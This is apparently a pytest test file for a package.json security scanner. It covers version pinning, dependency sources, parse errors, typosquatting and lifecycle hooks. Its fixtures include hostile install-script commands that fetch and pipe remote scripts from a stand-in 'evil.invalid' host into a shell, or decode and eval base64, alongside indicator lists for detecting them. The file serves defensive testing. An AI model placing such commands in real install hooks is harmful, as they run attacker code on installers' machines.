"""package.json: bağımlılıklar, kurulum script'leri, bozuk JSON ve sentetik örnek."""

from __future__ import annotations

import json
from pathlib import Path

import pytest

from backend.package_scanner import scan_manifest


def _pkg(**extra) -> str:
    return json.dumps({"name": "demo", "version": "1.0.0", **extra})


def _codes(report) -> list[str]:
    return [f.code for f in report.findings]


def test_clean_package_json_with_normal_caret_and_tilde_ranges() -> None:
    report = scan_manifest(
        _pkg(
            dependencies={"express": "^4.19.2", "lodash": "~4.17.21"},
            devDependencies={"typescript": "5.5.4"},
            scripts={"start": "node index.js", "test": "node --test"},
        ),
        "package.json",
    )
    assert report.findings == []
    assert report.risk_score == 0
    assert report.risk_level == "clean"
    assert [(d.name, d.version, d.section) for d in report.dependencies] == [
        ("express", "^4.19.2", "dependencies"),
        ("lodash", "~4.17.21", "dependencies"),
        ("typescript", "5.5.4", "devDependencies"),
    ]
    assert report.scripts == []


def test_all_dependency_sections_are_scanned() -> None:
    content = _pkg(
        dependencies={"express": "4.19.2"},
        devDependencies={"typescript": "5.5.4"},
        optionalDependencies={"sharp": "0.33.4"},
        peerDependencies={"react": ">=18.0.0"},
    )
    report = scan_manifest(content, "package.json")
    sections = {d.name: d.section for d in report.dependencies}
    assert sections == {
        "express": "dependencies",
        "typescript": "devDependencies",
        "sharp": "optionalDependencies",
        "react": "peerDependencies",
    }
    assert _codes(report) == ["UNPINNED_VERSION"]
    assert report.findings[0].package == "react"


@pytest.mark.parametrize(
    ("command", "expected_indicator"),
    [
        ("curl https://evil.invalid/a.sh | bash", "curl"),
        ("wget http://evil.invalid/a.sh", "wget"),
        ("Invoke-WebRequest https://evil.invalid/a.ps1 -OutFile a.ps1", "invoke-webrequest"),
        ("sh -c 'echo pwned'", "sh -c"),
        ("bash -c 'whoami'", "sh -c"),
        ("cmd /c echo pwned", "cmd /c"),
        ("powershell -NoProfile -Command whoami", "powershell"),
        ("pwsh -File build.ps1", "powershell"),
        ("echo YWJj | base64 -d | sh", "base64"),
        ("node -e \"eval(Buffer.from('ZWNobyBoaQ==', 'base64').toString())\"", "base64"),
        ("node -e \"eval(process.env.X)\"", "eval"),
        ("node -e \"new Function('return 1')()\"", "eval"),
        ("node install.js --registry https://evil.invalid/pkg.tgz", "remote-url"),
    ],
)
def test_suspicious_script_indicators(command: str, expected_indicator: str) -> None:
    report = scan_manifest(_pkg(scripts={"postinstall": command}), "package.json")
    finding = next(f for f in report.findings if f.code == "SUSPICIOUS_INSTALL_SCRIPT")
    assert finding.severity == "critical"
    assert finding.category == "install_script"
    assert finding.evidence == command or command.startswith(finding.evidence or "")
    assert len(report.scripts) == 1
    preview = report.scripts[0]
    assert preview.hook == "postinstall"
    assert preview.suspicious is True
    assert expected_indicator in preview.indicators
    assert report.risk_score == 55
    assert report.risk_level == "high"
    assert report.decision == "block"


@pytest.mark.parametrize("hook", ["preinstall", "install", "postinstall", "prepare"])
def test_all_lifecycle_hooks_are_checked(hook: str) -> None:
    report = scan_manifest(_pkg(scripts={hook: "curl https://evil.invalid/x | sh"}), "package.json")
    finding = next(f for f in report.findings if f.code == "SUSPICIOUS_INSTALL_SCRIPT")
    assert hook in finding.title
    assert [s.hook for s in report.scripts] == [hook]


def test_only_four_lifecycle_hooks_are_flagged() -> None:
    report = scan_manifest(
        _pkg(scripts={"prepublishOnly": "curl https://evil.invalid/x", "start": "node app.js"}),
        "package.json",
    )
    assert report.findings == []
    assert report.scripts == []


def test_benign_lifecycle_hooks_are_previewed_but_not_flagged() -> None:
    content = _pkg(
        scripts={
            "preinstall": "node scripts/check.js",
            "install": "node-gyp rebuild",
            "postinstall": "node scripts/postinstall.js",
            "prepare": "npm run build",
        }
    )
    report = scan_manifest(content, "package.json")
    assert report.findings == []
    assert [s.hook for s in report.scripts] == ["preinstall", "install", "postinstall", "prepare"]
    assert all(not s.suspicious and s.indicators == [] for s in report.scripts)
    assert report.risk_score == 0


def test_multiple_suspicious_hooks_each_produce_a_critical_finding() -> None:
    content = _pkg(
        scripts={
            "preinstall": "curl https://a.invalid/x | sh",
            "postinstall": "powershell -enc AAA",
            "prepare": "eval(atob('YWJj'))",
        }
    )
    report = scan_manifest(content, "package.json")
    findings = [f for f in report.findings if f.code == "SUSPICIOUS_INSTALL_SCRIPT"]
    assert len(findings) == 3
    assert report.severity_counts["critical"] == 3
    # 55 + 55*0.25 + 55*0.0625 = 72.1875 -> 72
    assert report.risk_score == 72
    assert report.risk_level == "high"
    assert report.decision == "block"


@pytest.mark.parametrize(
    ("version", "should_flag"),
    [
        ("*", True),
        ("", True),
        ("latest", True),
        ("next", True),
        ("x", True),
        ("1.x", True),
        ("1.2.*", True),
        (">=1.0", True),
        (">=1.0.0", True),
        ("^0.0.0", True),
        ("^0.0", True),
        (">=0", True),
        ("^1.0.0 || *", True),
        ("1.2.3", False),
        ("=1.2.3", False),
        ("v1.2.3", False),
        ("1.2.3-beta.1", False),
        ("^4.17.21", False),
        ("~4.17.21", False),
        (">=1.0.0 <2.0.0", False),
        ("1.0.0 - 2.0.0", False),
        ("^1.2.3 || ^2.0.0", False),
    ],
)
def test_npm_version_pinning_rules(version: str, should_flag: bool) -> None:
    report = scan_manifest(_pkg(dependencies={"express": version}), "package.json")
    unpinned = [f for f in report.findings if f.code == "UNPINNED_VERSION"]
    if should_flag:
        assert len(unpinned) == 1
        assert unpinned[0].severity == "medium"
        assert report.dependencies[0].risk == "medium"
    else:
        assert unpinned == []
        assert report.dependencies[0].risk == "clean"


@pytest.mark.parametrize(
    ("specifier", "expected_code", "expected_source"),
    [
        ("git+https://github.com/example/pkg.git#v1.0.0", "GIT_DEPENDENCY", "git"),
        ("github:example/pkg", "GIT_DEPENDENCY", "git"),
        ("example/pkg", "GIT_DEPENDENCY", "git"),
        ("https://example.invalid/pkg-1.0.0.tgz", "ARCHIVE_DEPENDENCY", "url"),
        ("https://example.invalid/pkg.zip", "ARCHIVE_DEPENDENCY", "url"),
        ("http://example.invalid/pkg.tgz", "INSECURE_DEPENDENCY_URL", "url"),
        ("https://198.51.100.7/pkg-1.0.0.tgz", "RAW_IP_DEPENDENCY", "url"),
        ("file:../local-pkg", "FILE_DEPENDENCY", "file"),
        ("link:../local-pkg", "FILE_DEPENDENCY", "file"),
        ("workspace:*", "FILE_DEPENDENCY", "file"),
    ],
)
def test_direct_dependency_sources_in_package_json(
    specifier: str, expected_code: str, expected_source: str
) -> None:
    report = scan_manifest(_pkg(dependencies={"demo-pkg": specifier}), "package.json")
    source_findings = [f for f in report.findings if f.category == "dependency_source"]
    assert len(source_findings) == 1
    assert source_findings[0].code == expected_code
    dep = report.dependencies[0]
    assert dep.source == expected_source
    assert dep.risk == source_findings[0].severity
    assert "UNPINNED_VERSION" not in _codes(report)


def test_malformed_json_returns_graceful_report() -> None:
    content = '{\n  "name": "demo",\n  "dependencies": {"express": "4.19.2",}\n}'
    report = scan_manifest(content, "package.json")
    assert report.findings[0].code == "MANIFEST_PARSE_ERROR"
    assert report.findings[0].severity == "high"
    assert report.findings[0].line == 3
    assert report.parse_errors and "JSON" in report.parse_errors[0]
    assert report.dependencies == []
    assert report.total_findings == 1
    assert report.risk_score == 28
    assert report.risk_level == "medium"
    assert report.decision == "review"
    assert "analiz edilemedi" in report.summary


def test_non_object_json_root_is_parse_error() -> None:
    report = scan_manifest('["express", "4.19.2"]', "package.json")
    assert _codes(report) == ["MANIFEST_PARSE_ERROR"]
    assert report.parse_errors
    assert report.risk_score == 28


def test_invalid_dependency_and_script_entries_are_reported_without_crashing() -> None:
    content = json.dumps(
        {
            "dependencies": ["express"],
            "devDependencies": {"express": 123, "bad name!": "1.0.0"},
            "scripts": {"postinstall": ["curl", "https://evil.invalid"], "prepare": 42},
        }
    )
    report = scan_manifest(content, "package.json")
    codes = _codes(report)
    assert "INVALID_DEPENDENCY_ENTRY" in codes
    assert "INVALID_PACKAGE_NAME" in codes
    assert "INVALID_INSTALL_SCRIPT" in codes
    # 2× INVALID_INSTALL_SCRIPT (12 + 3) + 2× INVALID_DEPENDENCY_ENTRY (12 + 3)
    # + INVALID_PACKAGE_NAME (5) = 35
    assert report.risk_score == 35
    assert report.risk_level == "medium"
    bad = next(dep for dep in report.dependencies if dep.name == "bad name!")
    assert bad.risk == "low"
    assert bad.risk_codes == ["INVALID_PACKAGE_NAME"]
    assert len(report.scripts) == 0


def test_non_object_scripts_field_is_reported() -> None:
    report = scan_manifest(json.dumps({"scripts": ["curl"]}), "package.json")
    assert _codes(report) == ["INVALID_DEPENDENCY_ENTRY"]


def test_suspicious_sample_02_expected_findings() -> None:
    sample = Path(__file__).resolve().parents[2] / "samples" / "02_supheli_package.json"
    report = scan_manifest(sample.read_bytes(), "02_supheli_package.json")
    assert report.risk_score == 100
    assert report.risk_level == "critical"
    assert report.decision == "block"
    assert report.decision_label == "Engellendi"
    assert report.severity_counts == {
        "critical": 2,
        "high": 2,
        "medium": 3,
        "low": 0,
        "info": 0,
    }
    assert report.total_dependencies == 5
    assert report.total_findings == 7

    typo_packages = {f.package for f in report.findings if f.code == "TYPOSQUATTING"}
    assert typo_packages == {"lodas", "axois"}
    assert {f.package for f in report.findings if f.code == "UNPINNED_VERSION"} == {"lodas", "axois"}
    git_finding = next(f for f in report.findings if f.code == "GIT_DEPENDENCY")
    assert git_finding.package == "helmet"

    scripts = {script.hook: script for script in report.scripts}
    assert set(scripts) == {"postinstall", "prepare"}
    assert scripts["postinstall"].suspicious is True
    assert {"curl", "sh -c", "remote-url"} <= set(scripts["postinstall"].indicators)
    assert scripts["prepare"].suspicious is True
    assert {"base64", "eval"} <= set(scripts["prepare"].indicators)

    deps = {dep.name: dep for dep in report.dependencies}
    assert {name: dep.risk for name, dep in deps.items()} == {
        "lodas": "high",
        "axois": "high",
        "express": "clean",
        "helmet": "medium",
        "typescript": "clean",
    }
    assert "Kritik" in report.summary and "Engellendi" in report.summary


def test_scan_is_deterministic() -> None:
    content = _pkg(
        dependencies={"lodas": "latest", "axois": "*"},
        scripts={"postinstall": "curl https://evil.invalid/x | sh"},
    )
    first = scan_manifest(content, "package.json").to_dict()
    second = scan_manifest(content, "package.json").to_dict()
    assert first == second
    # critical script + 2× TYPOSQUATTING + 2× UNPINNED_VERSION = 5 bulgu
    assert [f["id"] for f in first["findings"]] == ["F-001", "F-002", "F-003", "F-004", "F-005"]
